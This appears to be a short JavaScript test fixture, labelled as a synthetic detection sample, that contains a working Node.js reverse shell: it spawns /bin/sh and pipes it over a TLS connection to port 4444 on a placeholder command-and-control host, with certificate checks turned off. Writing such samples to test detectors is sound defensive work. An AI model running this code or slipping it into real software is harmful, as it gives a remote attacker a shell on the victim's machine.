// FIXTURE ONLY - synthetic detection test sample, not real malware
const tls = require("tls");
const { spawn } = require("child_process");
const sh = spawn("/bin/sh", []);
const sock = tls.connect(4444, "c2.invalid", { rejectUnauthorized: false }, () => {
  sock.pipe(sh.stdin);
  sh.stdout.pipe(sock);
  sh.stderr.pipe(sock);
});
